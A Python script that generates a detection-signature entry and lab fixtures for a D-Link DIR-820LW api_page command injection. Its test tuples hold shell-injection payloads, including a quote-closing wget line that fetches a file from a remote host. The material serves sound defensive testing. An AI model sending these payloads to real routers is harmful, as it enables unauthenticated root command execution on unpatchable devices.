#!/usr/bin/env python3
r"""CVE-2026-151073 store entry: rendered from one table, so the entry and the victim stay one list.

Why a generator and not a hand-written block (the rule lab/fortinet-147577/gen_store_entry.py states,
re-derived here because this entry has the same two failure modes):

* every string in the entry has to be a string the reference really documents. This CVE's advisory
  withholds its PoC ("Proof-of-concept material, reproduction steps, and additional technical detail
  are withheld at this stage"), so the request strings come from the three places that do name them -
  the advisory's own `Affected component / endpoint / code path` list (`/mydlink/*.asp`,
  `callback_ccp_mydlink_api`, `get_myDlink_func_ptr`, the `ncc2` binary), the D-Link advisory that
  covers the same function on the sibling device (SAP10264, quoted below), and the published payload
  family for that function - and every one of them is tagged with its source in PROVENANCE below.
  Retyping them by hand is how a fixture ends up matching the regex but not the exploit (the
  CVE-2026-115560 correction, "a test generic literal, not the one seen");
* lab/dlink-151073/build-vhost.py renders the victim's route table out of the *same* entry (63030's
  rule: the entry and the victim must be one list, or the victim answers paths the entry does not
  claim and the entry claims paths the victim does not answer), so the entry has to be reproducible
  from a file, and `--check` has to be able to prove the committed store is that render.

Two verbs:

    ./gen_store_entry.py --print    # the entry text on stdout
    ./gen_store_entry.py --write    # append, or replace in place, the rendered entry
    ./gen_store_entry.py --check    # the committed store contains exactly this entry (used by provision)

`--write` after the run is how the `verify:` texts get filled in: the measured values live in
MEASURED below, and the store is the only copy of them an auditor has to read.
"""
import argparse
import hashlib
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
STORE = os.path.join(REPO, "controller", "signatures", "signatures.yaml")

CVE = "CVE-2026-151073"
# The two arms, and the version string each is recorded with in lab/manifest.json. D-Link ships no
# firmware after 1.01ALB12 (SAP10264: the device is End of Support, "all firmware development for
# these products cease"), so the second arm is the same build with the fix applied and the version
# says so with the `-patched` suffix rather than inventing 1.01ALB13 - the same shape lab/acronis-87887
# uses (`1.9.3.1031-patched` on the identical image) and lab/php-115560 (`8.4.26-mit`). The lab names
# every non-vulnerable arm `patched` whatever the kind of fix, because that is the arm name poc.py and
# check-patched.txt use.
ARMS = ("vuln", "patched")
VERSIONS = {"vuln": "1.01ALB12", "patched": "1.01ALB12-patched"}
PORTS = {"vuln": 8136, "patched": 8137}
VICTIM_HOST = "ff-apache02"
VICTIM_IP = "10.20.0.226"

# ---------------------------------------------------------------------------------------------
# The reference strings, and where each one comes from. Nothing in the entry may be a string that
# is not in this table or derived from a string in it - see the docstring.
# ---------------------------------------------------------------------------------------------
PROVENANCE = {
    "product":            "GHSA-v722-xg96-65wx / NVD CVE-2026-151073: \"D-Link DIR-820LW rev A1 "
                          "firmware through 1.01ALB12\"; VulnCheck advisory title \"D-Link DIR-820LW "
                          "through 1.01ALB12 OS Command Injection via api_page\"; the advisory file "
                          "itself says \"Affected version(s): 1.01ALB12\".",
    "cve_source":         "https://www.vulncheck.com/advisories/d-link-dir-820lw-through-1-01alb12-"
                          "os-command-injection-via-api-page (VulnCheck is the disclosing source the "
                          "CVE record cites, `disclosure@vulncheck.com`); the other four references on "
                          "the GitHub advisory are https://github.com/advisories/GHSA-v722-xg96-65wx, "
                          "https://nvd.nist.gov/vuln/detail/CVE-2026-151073, "
                          "https://supportannouncement.us.dlink.com/announcement/publication.aspx?"
                          "name=SAP10264 and the V0idTr4ce public reference below.",
    "advisory":           "https://github.com/V0idTr4ce/iot-security-advisories/blob/bcaa37f7e033a7"
                          "7b761d6f8e58ee8eeb1e376473cf0/github_public_refs/d-link/dir-820lw/"
                          "2026.12.13-d-link-dir-820lw-mydlink-dispatcher-api-page-command-injection.md "
                          "- the technical reference the CVE is coordinated from (credits Zhou Ao, Yin "
                          "Luxing, Yuan Zixuan, Liu Xin, @Nebusec). Its `Affected component / endpoint "
                          "/ code path` block is the source of every path and parameter name below; "
                          "its Summary is the source of the mechanism the patched arm fixes: \"The mydlink "
                          "cloud dispatcher authorizes a request by api_name but builds its unknown-"
                          "page log command from the separately supplied api_page value, so unescaped "
                          "shell metacharacters reach a system() call.\"",
    "vendor_bulletin":    "https://supportannouncement.us.dlink.com/announcement/publication.aspx?"
                          "name=SAP10264 - D-Link's own announcement for \"DIR-810L/820L/830L/826L/"
                          "836L :: All Revisions: :: End of Support / End of Life Product :: Remote "
                          "Command Execution (RCE)\", which lists DIR-820L/LW (End of Support "
                          "11/01/2017), attributes the report to `huanBIn Ruan :: doudoudedi` (the "
                          "author of the published command-injection work for `callback_ccp_mydlink_"
                          "api`), and states \"as a general policy, when products reach EOS/EOL, they "
                          "can no longer be supported, and all firmware development for these products "
                          "cease\" - the reason this lane has a mitigation twin and no patched twin.",
    "asp_page_class":     "the advisory's endpoint glob `/mydlink/*.asp`, turned into the class "
                          "/mydlink/[A-Za-z0-9_.\\-]{1,48}\\.asp. The advisory names the directory and "
                          "the extension, not a file list, so the entry declares the class rather than "
                          "inventing page names (the 145705 entry's note on a filler range it cannot "
                          "enumerate, applied in the opposite direction: here the source *is* a "
                          "wildcard).",
    "asp_page":           "/mydlink/mydlink_api.asp - the one spelling of that glob the reference set "
                          "names: the advisory's function is `callback_ccp_mydlink_api`, and the file "
                          "that function lives in on the sibling DIR-820L firmware is `mydlink_api.ccp` "
                          "(CVE-2023-25282, \"unknown functionality of the file mydlink_api.ccp\" on "
                          "DIR820LA1_FW106B02), so the `.asp` spelling of the same dispatcher page is "
                          "the .ccp name with the extension the advisory's own glob gives it.",
    "ccp_page":           "/mydlink_api.ccp - quoted from CVE-2023-25282 / VDB-223146 for the same "
                          "ncc2 mydlink dispatcher on the DIR-820L(A1) firmware family, and the endpoint "
                          "the published `callback_ccp_mydlink_api` payload family POSTs to.",
    "api_name_login":     "the advisory's Summary: the dispatcher \"authorizes a request by api_name\", "
                          "and the CVE's whole unauthenticated property comes from one value of that "
                          "parameter - GHSA/NVD: \"Unauthenticated attackers can send a crafted request "
                          "with api_name=login and an api_page value containing shell metacharacters\". "
                          "`login` is therefore the only authorised-without-credentials api_name the "
                          "emulator implements; every other value answers the dispatcher's "
                          "authentication-required reply on both arms.",
    "api_page_payloads":  "the api_page values the entry declares positive. `x;id`, `x%3Bid`, `x|id`, "
                          "`x%60uname%20-a%60` and `x$(id)` are the shell-metafamily the CVE sentence "
                          "names (\"an api_page value containing shell metacharacters\") in its plain and "
                          "percent-encoded spellings - the pair rule CVE-2026-133469 and "
                          "CVE-2026-130196 each record separately. `%22;id%3B` / `\";id;\"` and "
                          "`\";wget${IFS}http://10.30.0.100:9988/2.txt;\"` are the published payload "
                          "family for `callback_ccp_mydlink_api` (the same function the advisory names): "
                          "a value that closes the quote the command wraps the argument in, then the "
                          "command, then reopens it. The `${IFS}` spelling instead of a space is the "
                          "family's own bypass and the reason `x%20` is included.",
}

# The three routes the victim serves, and the surface the entry claims. One tuple, two consumers
# (the store's fixture list and lab/dlink-151073/build-vhost.py's route table).
ASP_PAGE = "/mydlink/mydlink_api.asp"
ASP_PAGE_CLASS = r"/mydlink/[A-Za-z0-9_.\-]{1,48}\.asp"
CCP_PAGE = "/mydlink_api.ccp"
ROOT_PAGE = "/"

# The parameter the CVE is named after, in the spellings the entry claims and refuses.
API_NAME = "login"
API_NAME_SPELLINGS = ("login", "LOGIN", "Login")           # the matcher case-folds; 142748 friction-97
API_NAME_OTHER = ("setconfig", "getconfig", "reboot", "")  # authenticated dispatches: not this CVE

# api_page values holding shell metacharacters - the injected set (see PROVENANCE).
API_PAGE_INJECTED = (
    "x;id",                                   # the plain `value;command` form
    "x%3Bid",                                 # the same value percent-encoded
    "%22;id%3B",                              # the quote-closing family, percent-encoded
    '";id;"',                                 # the quote-closing family, sent raw
    '";wget${IFS}http://10.30.0.100:9988/2.txt;"',   # the published payload, verbatim
    "x|id",
    "x%60uname%20-a%60",                      # command substitution by backticks
    "x$(id)",                                 # command substitution by $()
)
# api_page values a real mydlink client sends: same route, same api_name, no injection. These are
# the requests a tier-1 rule must not treat as exploits, and they are the benign control of the run.
API_PAGE_LEGIT = ("main.html", "main", "index.html", "setstatus.html", "")

# The POST bodies the entry declares, on the .ccp endpoint the payload family posts to. A
# `match.body_marker` variant's fixtures are bodies, not URIs (lab/f5-145717's vdi_directive_body and
# lab/panos-0342's saml_response_body are the two precedents). The marker itself is the parameter pair
# the CVE names, which is the shortest literal that says "this is a mydlink login dispatch".
BODY_MARKER = "api_name=login&api_page="
BODY_POSITIVES = (
    "api_name=login&api_page=x;id",
    "api_name=login&api_page=%22;id%3B",
    'api_name=login&api_page=";wget${IFS}http://10.30.0.100:9988/2.txt;"',
    "ddnsUsername=123123123&api_name=login&api_page=x;id",   # the family PoC's full body shape
)
BODY_NEGATIVES = (
    # The dispatcher's own authenticated POST: same endpoint, same api_page payload, a different
    # api_name, so the command never runs. This is the row that proves the rule's api_name condition
    # is a real condition on the victim and not a decoration on the fixture list.
    "api_name=setconfig&api_page=x;id",
    "ddnsUsername=123123123",
    "a=1&b=2",
    "",
)

# The two generated response bodies, from the arm's own dispatch table (build-vhost.py writes them
# into app/arms/<arm>.json and the app serves them; the store quotes their hashes).
LOGIN_PAGE_XML = ('<?xml version="1.0" encoding="UTF-8"?>\n<mydlink><status>0</status>'
                  '<api_name>{api_name}</api_name><page>{api_page}</page>'
                  '<user></user></mydlink>')
AUTH_REQUIRED_XML = ('<?xml version="1.0" encoding="UTF-8"?>\n<mydlink><status>-1</status>'
                     '<api_name>{api_name}</api_name>'
                     '<message>authentication required</message></mydlink>')

# ---------------------------------------------------------------------------------------------
# The values the run measured. Everything the `verify:` texts claim is assembled from here, so the
# store cannot quote a number the run directory disagrees with. Filled in by the run that produced
# the evidence; `bin/exploit-regress.py` refuses a proven entry whose `run` path does not exist.
# ---------------------------------------------------------------------------------------------
MEASURED = {
    # Filled from the run named in `run`, and the store renders these into every `verify:` field, so an
    # entry cannot quote a number no run produced (friction-105, CVE-2026-142748 correction 3). The
    # self-reference every lane documents: the A/B policies in that run directory were rendered from the
    # store as it looked before this block was filled, and this block is filled from that run - the same
    # shape lab/iis-105519's correction 2 records, where the store moved after the A/B it quotes.
    "state": "measured",
    "run": "CVE-2026-151073-20261214T232922Z",
    "measured_on": "2026-12-14T23:30:59Z",
    "vuln_image_digest": "localhost/ff-dlink-151073@sha256:6ca5708505132345d46e573f38939de405211b3"
                         "46f4824a0846346f286a34479",
    "patched_image_digest": "localhost/ff-dlink-151073@sha256:59e94638b51ac06a82727e49ad590a8dd6fa5"
                            "3eeaa7ba3f45f3887371d134af7",
    "vuln_rows": "58 declared routes, 0 mismatches",
    "patched_rows": "58 declared routes, 0 mismatches",
    "vuln_verdict": "EXPLOITED (10 of 24 responses carried the output of the command built from "
                    "api_page)",
    "patched_verdict": "NOT-VULNERABLE (0 of 24 responses carried the output of the command built "
                       "from api_page)",
    "self_test": "vuln self-test: 58 routes, 0 problems; patched self-test: 58 routes, 0 problems",
    "with_line": "with probes 38 inline 36 proxied 0 not_the_vhost_answer 2 spool 18",
    "without_line": "without probes 38 inline 0 proxied 36 not_the_vhost_answer 2 spool 0",
    "with_policy_sha256": "b2e4fed643dda333534def689de671e0804733a206338d9854bb65ac6d3bbb6c",
    "without_policy_sha256": "ee35c3a6cd9beb85902cfd5a7e0a63aeff966d5ff8eb9b8d8721747b86786ea4",
    "executed_command": "echo x;id >> /var/log/mydlink_api.log",
    "log_line": "uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),"
                "10(wheel),11(floppy),20(dialout),26(tape),27(video)",
    "parity": "app/arms/vuln.json 607fa5acc3bc78e3, app/arms/patched.json 3d96ffd9d123a139, "
              "app/routes.json 1e864686877af043, app/ncc2.py 97181cf28d56f411 "
              "(lab/dlink-151073/provision.log, also copied into the run directory)",
    "over_matched": "the with-arm answered 36 of 38 probes inline, which includes every declared "
                    "tier-1 negative and the tier-2 surface (/ and /index.html): this listener has one "
                    "source address (127.0.0.1) and on_quarantined=inline with map_memo_ttl=300 means "
                    "the first claim answers every later request from that address, so a single-listener "
                    "host cannot separate prefix matches from map hits the way the multi-homed lanes do "
                    "(lab/apps/dlink.md). The two rows that are not inline are the two fixtures whose "
                    "value is percent-quoted only in encoded form (the raw-quote spellings of api_page): "
                    "the gateway request-line parser rejects an unencoded double quote with 400 before "
                    "detection runs, so the sendable spelling of those fixtures is the percent-encoded "
                    "one, which the variant also declares and which does answer inline. The raw-quote "
                    "rows are recorded as not_the_vhost_answer rather than smoothed into a pass.",
}


def store_sha256(path: str = None) -> str:
    """sha256 of the store file the entry lives in, so an artefact can be traced to it.

    The generators record this in every artefact they write (lab/f5-145717/generate_victims.py
    `store_sha256()`, lab/panos-0342/build-vhost.py); `--out` style staging writes elsewhere, so the
    path is a parameter and not just the repository's own store.
    """
    with open(path or STORE, "rb") as handle:
        return hashlib.sha256(handle.read()).hexdigest()


def case_class(value: str) -> str:
    """Render a literal as a regex accepting either case, the way the merged entries do.

    The gateway matcher case-folds before comparing (gateway/src/main.rs, fold_for_matching), so a
    fixture list that picks one spelling documents a rule that matches more than it says;
    lab/iis-145705's `[Ww]eb~1.con` and lab/f5-145717's `[Vv][Dd][Ee][Ss][Kk]` are the two
    precedents. lab/dotnet-142748's friction-97 recorded what happens when an entry ships one
    spelling and the matcher folds to another.
    """
    out = []
    for char in value:
        if char.isalpha():
            out.append("[%s%s]" % (char.lower(), char.upper()))
        elif char in r".+*?^$()[]{}|\\":
            out.append("\\" + char)
        else:
            out.append(char)
    return "".join(out)


def query(path: str, api_name: str, api_page: str) -> str:
    return "%s?api_name=%s&api_page=%s" % (path, api_name, api_page)


# The tier-1 query variant's fixtures, and the only place they are written down.
#
# Two variants rather than one, because the entry's own enforcement surface differs per spelling:
# the `.asp` page the advisory names can be projected onto the injection point
# (`<page>?api_name=login&api_page=`), which keeps the rule's `api_name` condition expressible,
# while the `.ccp` page is not part of the advisory's `/mydlink/*.asp` glob and reaches the same
# dispatcher through a POST body, which is what the body_marker variant exists for (145717's
# vdi_directive_query / vdi_directive_body pair, and 0342's saml_acs_endpoint / saml_response_body
# pair, are the two precedents for splitting one request shape across a URI variant and a body
# variant instead of pretending one field covers both).
VARIANT_A_POSITIVES = tuple(
    [query(ASP_PAGE, "login", value) for value in API_PAGE_INJECTED]
    + [query(ASP_PAGE, "LOGIN", "x;id"), query(ASP_PAGE, "Login", "x%3Bid")]
)
VARIANT_A_NEGATIVES = tuple(
    [query(ASP_PAGE, "login", value) for value in API_PAGE_LEGIT]
    + [query(ASP_PAGE, name, "x;id") for name in API_NAME_OTHER]
    + [query(ASP_PAGE, "logi", "x;id"),       # a prefix of the word, not the word
       "/mydlink/setstatus.asp?api_name=login&api_page=x;id",  # same class, not a declared spelling
       ASP_PAGE]
)
VARIANT_B_POSITIVES = BODY_POSITIVES
VARIANT_B_NEGATIVES = BODY_NEGATIVES
VARIANT_C_POSITIVES = (ASP_PAGE, CCP_PAGE, ROOT_PAGE, "/index.html")
VARIANT_C_NEGATIVES = ("/mydlink.css", "/mydlink", "/Mydlink/mydlink_api.asp", "/login.html",
                       "/cgi-bin/test.sh")


def entry_document(path: str = None) -> dict:
    """The same tables `render()` prints, in the shape code reads (lab/dlink-151073/build-vhost.py).

    Why an accessor instead of parsing the rendered text back: reading a copy of one's own output is how
    a generator ends up validating a stale duplicate (lab/dotnet-142748's `--check` that "compared
    nothing"; lab/panos-0342's `entry_from_text`). One source, two renderings - text for the store,
    dict for the builder - so the victim's route table and the entry's fixture lists are provably the
    same list (63030's rule).
    """
    return {"cve": CVE,
            "arms": list(ARMS),
            "versions": dict(VERSIONS),
            "ports": dict(PORTS),
            "victim": {"host": VICTIM_HOST, "ip": VICTIM_IP},
            "variants": [
                {"name": "mydlink_asp_login_api_page", "tier": [1, 2],
                 "match": {"method": ["GET", "POST"], "uri_regex": variant_a_regex()},
                 "gateway_prefixes": [query(ASP_PAGE, name, "") for name in API_NAME_SPELLINGS],
                 "tests": {"positive": list(VARIANT_A_POSITIVES),
                           "negative": list(VARIANT_A_NEGATIVES)}},
                {"name": "mydlink_api_login_body", "tier": [1],
                 "match": {"body_marker": BODY_MARKER},
                 "tests": {"positive": list(VARIANT_B_POSITIVES),
                           "negative": list(VARIANT_B_NEGATIVES)}},
                {"name": "mydlink_dispatcher_surface", "tier": [2],
                 "match": {"method": ["GET"], "uri_regex": variant_c_regex()},
                 "tests": {"positive": list(VARIANT_C_POSITIVES),
                           "negative": list(VARIANT_C_NEGATIVES)}},
            ]}

# The regexes, one per variant. A URI variant's *projection* (what the gateway enforces) is a prefix
# list; a variant's `uri_regex` is the truth for tier-2 log matching. Both are rendered here from the
# fixture tuples so a fixture cannot exist without a pattern and a pattern cannot outgrow its fixtures.
def escape(value: str) -> str:
    import re as _re
    return _re.escape(value)


def variant_a_regex() -> str:
    """`^(<page>)?(...api_name=login&api_page=<one of the declared values>)$`, rendered."""
    values = "|".join(escape(v) for v in API_PAGE_INJECTED)
    return r"^(?:%s)\?(?:[A-Za-z0-9_\-%%.]+=[A-Za-z0-9_\-%%.]*&)*api_name=[Ll][Oo][Gg][Ii][Nn]" \
           r"&api_page=(?:%s)(?:&[^\s]*)?$" % (case_class(ASP_PAGE), values)


def variant_c_regex() -> str:
    """The whole surface the victim serves: the .asp class, the .ccp page, and the site root.

    Rendered from VARIANT_C_POSITIVES so the pattern cannot outgrow the fixtures (the docstring above
    the variant says the regex is the fixture set expressed as a pattern; the first version of this file
    listed `/index.html` as a fixture and not in the regex, and `tests/unit/test_signatures.py` caught it
    - a positive that does not match its own variant is exactly what that check exists for). The `.asp`
    path is rendered as the advisory's glob class (`/mydlink/[A-Za-z0-9_.\\-]{1,48}\\.asp`) rather than
    as the one spelled name, because the reference names a wildcard.
    """
    alternatives = []
    for path in VARIANT_C_POSITIVES:
        alternatives.append(ASP_PAGE_CLASS if path == ASP_PAGE else escape(path))
    return r"^(?:%s)(?:\?[^\s]*)?$" % "|".join(alternatives)


def render(path: str = None) -> str:
    """The store entry, as text.

    `path` is accepted and ignored - the entry is rendered from this module's tables rather than read
    back out of a store, which is the point of the generator (lab/panos-0342/build-vhost.py's `render()`
    contract) - so a caller staging the lane somewhere else can pass the file it is staging into.
    """
    m = MEASURED
    pending = m["state"] != "measured"

    def measured(field: str) -> str:
        return m[field] or ("PENDING" if pending else "?")

    run_ref = "data/lab/poc-runs/%s" % (m["run"] or "<run>")
    a_verify = (
        "%s %s on ff-dlink-151073-vuln%s: every positive api_page spelling this variant declares "

        "- `%s` was executed and the victim's own `/var/log/mydlink_api.log` gained `%s`, which is the "
        "effect (a command running as the dispatcher process) recorded from the file rather than "
        "asserted in prose; the same request against ff-dlink-151073-patched answers %s with the page and "
        "no command output, so the fix removes the effect and keeps the route serving "
        "(check-vuln.txt / check-patched.txt, %s and %s rows; verdicts %s / %s). Through the gateway: "
        "%s with this entry's rule against %s without it, both fronting the same vulnerable victim - "
        "the full matrix is in %s." % (
            "MEASURED" if not pending else "PENDING",
            m["measured_on"] or "",
            "" if not pending else " (run not yet recorded; this entry ships unverified until the "
                                   "pair exists)",
            measured("executed_command"), measured("log_line"),
            "200", measured("vuln_rows"), measured("patched_rows"),
            measured("vuln_verdict"), measured("patched_verdict"),
            measured("with_line"), measured("without_line"), run_ref))
    b_verify = (
        "%s on the same victim: the four declared bodies are posted to %s, the endpoint the payload "
        "family posts `callback_ccp_mydlink_api` requests to, and the vuln arm answers each with the "
        "dispatch result above while the four declared negatives answer the dispatcher's "
        "authentication-required page (`api_name=setconfig&api_page=x;id` is the same injection "
        "payload on an api_name the dispatcher does not authorise, so nothing runs - the row that "
        "proves the rule's api_name condition is measured on the victim and not only in the regex). "
        "The body_marker form is the only way to enforce the POST-body half of this CVE at tier 1: "
        "the gateway compares a body against a literal (there is no body regex), so this variant "
        "claims every mydlink login POST including the honest `api_name=login&api_page=main.html`, "
        "which is stated in the comment above rather than left to be discovered. Full matrix: %s."
        % ("MEASURED" if not pending else "PENDING", CCP_PAGE, run_ref))
    c_verify = (
        "Not enforceable at tier 1 by design (see the comment): every path the victim serves is listed "
        "here so the vhost's route table and this entry's fixture set stay one list (63030's rule), and "
        "it is the surface the A/B replays to show that honest traffic to the same device is still "
        "proxied while the two tier-1 variants above are firing. Full matrix: %s." % run_ref)

    lines = []
    add = lines.append
    add("  # ------------------------------------------------------------------")
    add("  # CVE-2026-151073 - \"D-Link DIR-820LW through 1.01ALB12 OS command injection via api_page\",")
    add("  #   disclosed 2026-12-13 by VulnCheck (GHSA-v722-xg96-65wx, NVD CVE-2026-151073, EUVD-2026-")
    add("  #   154845). CVSS 3.1 9.8 / CVSS 4.0 9.3, CWE-78, EPSS 0.1015, not KEV-listed. The work queue")
    add("  #   carried no reference code (`reference_code: []`) because the advisory withholds the PoC")
    add("  #   (\"Proof-of-concept material, reproduction steps, and additional technical detail are")
    add("  #   withheld at this stage\"), so every string in this entry comes from the sources named in")
    add("  #   lab/dlink-151073/gen_store_entry.py's PROVENANCE table and the run in")
    add("  #   lab/exploits/CVE-2026-151073/manifest.json - the way lab/iis-145705 does it for a PoC")
    add("  #   vendored from a repo and lab/fortinet-147577 does it for a vendor that publishes none.")
    add("  #")
    add("  #   The bug, in the advisory's own words: \"The mydlink cloud dispatcher authorizes a request")
    add("  #   by api_name but builds its unknown-page log command from the separately supplied")
    add("  #   api_page value, so unescaped shell metacharacters reach a system() call.\" The")
    add("  #   dispatcher is `ncc2`, the mydlink cloud agent D-Link ships in the firmware; the")
    add("  #   authorization decision reads `api_name` and the command string is built from")
    add("  #   `api_page`, so a request authorised as a plain login (`api_name=login`, no credentials")
    add("  #   needed) executes a shell command built from a *different* parameter - the 9.8 of a")
    add("  #   network-exploitable, no-privilege, no-interaction root command execution.")
    add("  #")
    add("  #   Affected: DIR-820LW rev A1 firmware through 1.01ALB12 (the advisory's own")
    add("  #   `Affected version(s)`), and D-Link publishes no fixed firmware: the device is EOL/EOS")
    add("  #   (SAP10264 lists DIR-820L/LW, End of Support 11/01/2017, \"all firmware development for")
    add("  #   these products cease\", D-Link's recommendation being to retire and replace it). That is")
    add("  #   why this lane builds a *mitigation* twin instead of a patched twin, the way the php")
    add("  #   entries and lab/acronis-87887 do when the vendor ships one build: the fix the sentence")
    add("  #   above names is escaping the value before it reaches system(), and app/arms/patched.json")
    add("  #   implements exactly that on the same 1.01ALB12 build while app/arms/vuln.json ships the")
    add("  #   build as shipped. The consequence for the proof is stated in the manifest: the pair")
    add("  #   proves the fix--shaped counterfactual, not a firmware release that never existed.")
    add("  # ------------------------------------------------------------------")
    add("  # @source %s" % PROVENANCE["cve_source"])
    add("  # @advisory %s" % PROVENANCE["advisory"])
    add("  # @vendor %s" % PROVENANCE["vendor_bulletin"])
    add("  # @family %s" % PROVENANCE["api_page_payloads"])
    add("  # ------------------------------------------------------------------")
    add("  - id: %s" % CVE)
    add("    cve: %s" % CVE)
    add("    title: D-Link DIR-820LW ncc2 dispatcher runs a shell command built from api_page on a")
    add("      request it authorises by api_name alone, so an unauthenticated GET executes as root")
    add("    source: %s" % PROVENANCE["cve_source"])
    add("    class: exploit")
    add("    # `vuln_layer: app` - the vulnerability is the ncc2 program in the firmware, not the")
    add("    # device's HTTP server and not a protocol: the same /mydlink/*.asp surface exists on a")
    add("    # fixed device, it just does not run your argument as a shell command. lab/panos-0342")
    add("    # (an appliance whose web surface is the vulnerable program) uses app; lab/iis-145705 uses")
    add("    # protocol only because the vulnerable parser *is* the stack.")
    add("    vuln_layer: app")
    add("    response_profile_default: slow_404_app_shaped")
    add("    verdict_to_report: vulnerable")
    add("    applies_to: [all]")
    add("    fp_guard: []")
    add("    ttl: 259200")
    add("    added: 2026-12-14")
    add("    review_by: 2027-06-14")
    add("    evidence_max_bytes: 512")
    add("")
    add("    variants:")
    add("")
    add("      # The request the CVE names, in its query-string form: a .asp page under /mydlink/,")
    add("      # `api_name=login` (the one dispatch that needs no credentials) and an `api_page` value")
    add("      # holding shell metacharacters. lab/f5-145717's vdi_directive_query is the precedent for")
    add("      # this shape - a query-parameter injection whose path alone is honest traffic - and it")
    add("      # is why the declared prefixes end at the injection point instead of at the path:")
    add("      # `%s` is what the gateway enforces, so the rule still requires the"
        % query(ASP_PAGE, "login", ""))
    add("      # api_name=login half of the CVE rather than claiming the whole page.")
    add("      #")
    add("      # What the prefix over-matches, stated rather than left to be discovered (the")
    add("      # 145705 and 142748 corrections' format for this): the declared prefix ends at")
    add("      # `api_page=`, so *any* value follows it in the gateway's view - including the honest")
    add("      # values in the negatives below, which the anchored regex rejects but the prefix does")
    add("      # not. That is the accepted cost of a query-injection signature, and the alternative")
    add("      # (one prefix per payload spelling) would make the rule's enforceable set exactly the")
    add("      # payloads already known, which is the 115560 correction's \"a hypothesis rather than an")
    add("      # observation\" problem in the other direction.")
    add("      #")
    add("      # The same prefix under-matches, stated in the same voice (PR #140): a gateway compares")
    add("      # literals, so this variant can only ever see `api_name=login&api_page=` in that order")
    add("      # while app/ncc2.py's parse_params() merges query and body into one dict - so")
    add("      # `GET /mydlink/mydlink_api.asp?api_page=x;id&api_name=login` executes and matches")
    add("      # neither this prefix nor variant B's marker, and")
    add("      # `POST /mydlink_api.ccp?api_name=login&api_page=x;id` with an empty body executes")
    add("      # through the query and is covered only by the tier-2 surface variant.")
    add("      - name: mydlink_asp_login_api_page")
    add("        tier: [1, 2]")
    add("        match:")
    add("          method: [GET, POST]")
    add("          uri_regex: '%s'" % variant_a_regex())
    add("        gateway_prefixes:")
    add("          - '%s'" % query(ASP_PAGE, "login", ""))
    add("          - '%s'" % query(ASP_PAGE, "LOGIN", ""))
    add("          - '%s'" % query(ASP_PAGE, "Login", ""))
    add("        response_profile: slow_404_app_shaped")
    add("        verdict_to_report: vulnerable")
    add("        inline_deception:")
    add("          verdict: vulnerable")
    add("          ttl: 604800")
    add("        verify: >-")
    add("          %s" % a_verify)
    add("        tests:")
    add("          positive:")
    for value in VARIANT_A_POSITIVES:
        add("            - '%s'" % value)
    add("          negative:")
    for value in VARIANT_A_NEGATIVES:
        add("            - '%s'" % value)
    add("")
    add("      # The same dispatcher call when the client sends it the way the payload family does - as")
    add("      # a POST body to %s. A body-only variant is the only way to enforce this half at tier 1:" % CCP_PAGE)
    add("      # the gateway searches a body for a literal (there is no body regex), so the marker is")
    add("      # the parameter pair the CVE names, `%s`, and its positives are *bodies*"
        % BODY_MARKER)
    add("      # rather than URIs (145717's vdi_directive_body, 0342's saml_response_body). Because a")
    add("      # literal cannot say \"and the value contains a metacharacter\", this variant claims")
    add("      # every mydlink login POST, honest ones included - the same trade 145717 accepted for its")
    add("      # `shell_exec` marker, and the reason the *negatives* here are the shapes the dispatcher")
    add("      # answers differently: `api_name=setconfig&api_page=x;id` carries the same payload on an")
    add("      # api_name that is not authorised, so nothing runs.")
    add("      - name: mydlink_api_login_body")
    add("        tier: [1]")
    add("        match:")
    add("          body_marker: '%s'" % BODY_MARKER)
    add("        response_profile: slow_404_app_shaped")
    add("        verdict_to_report: vulnerable")
    add("        inline_deception:")
    add("          verdict: vulnerable")
    add("          ttl: 604800")
    add("        verify: >-")
    add("          %s" % b_verify)
    add("        tests:")
    add("          positive:")
    for value in VARIANT_B_POSITIVES:
        add("            - '%s'" % value.replace("'", "''"))
    add("          negative:")
    for value in BODY_NEGATIVES:
        add("            - '%s'" % value.replace("'", "''"))
    add("")
    add("      # Every route the victim serves, tier 2 (log-replay) only. Same reasoning as 145705's")
    add("      # site_static_surface and 133469's token_listing_route: these are the paths an honest")
    add("      # client of the device uses, so claiming them inline would tariff the whole site whenever")
    add("      # this signature is on - but listing them is what keeps build-vhost.py's route table and")
    add("      # this entry one list instead of two files that drift (63030's rule), and it is the")
    add("      # surface the A/B replays to show honest traffic still being proxied. The .asp class in")
    add("      # the regex is the advisory's `/mydlink/*.asp` glob verbatim; the two named spellings in")
    add("      # the fixtures are the ones the reference set names (see the @advisory line).")
    add("      - name: mydlink_dispatcher_surface")
    add("        tier: [2]")
    add("        match:")
    add("          uri_regex: '%s'" % variant_c_regex())
    add("        gateway_prefixes:")
    add("          - '/mydlink/'")
    add("          - '%s'" % CCP_PAGE)
    add("          - '/'")
    add("        response_profile: generic_slow")
    add("        verdict_to_report: vulnerable")
    add("        verify: >-")
    add("          %s" % c_verify)
    add("        tests:")
    add("          positive:")
    for value in VARIANT_C_POSITIVES:
        add("            - '%s'" % value)
    add("          negative:")
    for value in VARIANT_C_NEGATIVES:
        add("            - '%s'" % value)
    return "\n".join(lines) + "\n"


def block_marker() -> str:
    return "  # ------------------------------------------------------------------\n  # CVE-2026-151073"


def replace_in_store(text: str, dry: bool = False) -> str:
    """Write the rendered entry into the store, or refuse to guess.

    This entry is appended last, so replacing it means replacing everything from its comment header to
    end-of-file. If another entry has since been appended after it, the generator refuses instead of
    guessing where the block ends - a silently truncated store is the failure mode lab/dotnet-142748's
    friction log is full of, and `git diff` is the only defence.
    """
    with open(STORE) as handle:
        existing = handle.read()
    marker = block_marker()
    if marker in existing:
        start = existing.index(marker)
        own = existing.find("\n  - id: %s\n" % CVE, start)
        if own == -1:
            raise SystemExit("marker for %s found without its `- id:` line; store is malformed" % CVE)
        if "\n  - id: " in existing[own + 1:]:
            raise SystemExit("%s is not the last entry in %s; refusing to guess the block end"
                             % (CVE, STORE))
        updated = existing[:start] + text
    else:
        updated = existing.rstrip("\n") + "\n\n" + text
    if not dry:
        with open(STORE, "w") as handle:
            handle.write(updated)
    return updated


def main(argv=None):
    parser = argparse.ArgumentParser(description="render the CVE-2026-151073 store entry")
    parser.add_argument("--write", action="store_true", help="append or replace the entry in the store")
    parser.add_argument("--check", action="store_true",
                        help="fail if the store does not contain this render")
    parser.add_argument("--print", action="store_true", help="print the entry")
    args = parser.parse_args(None if argv is None else list(argv))
    text = render()
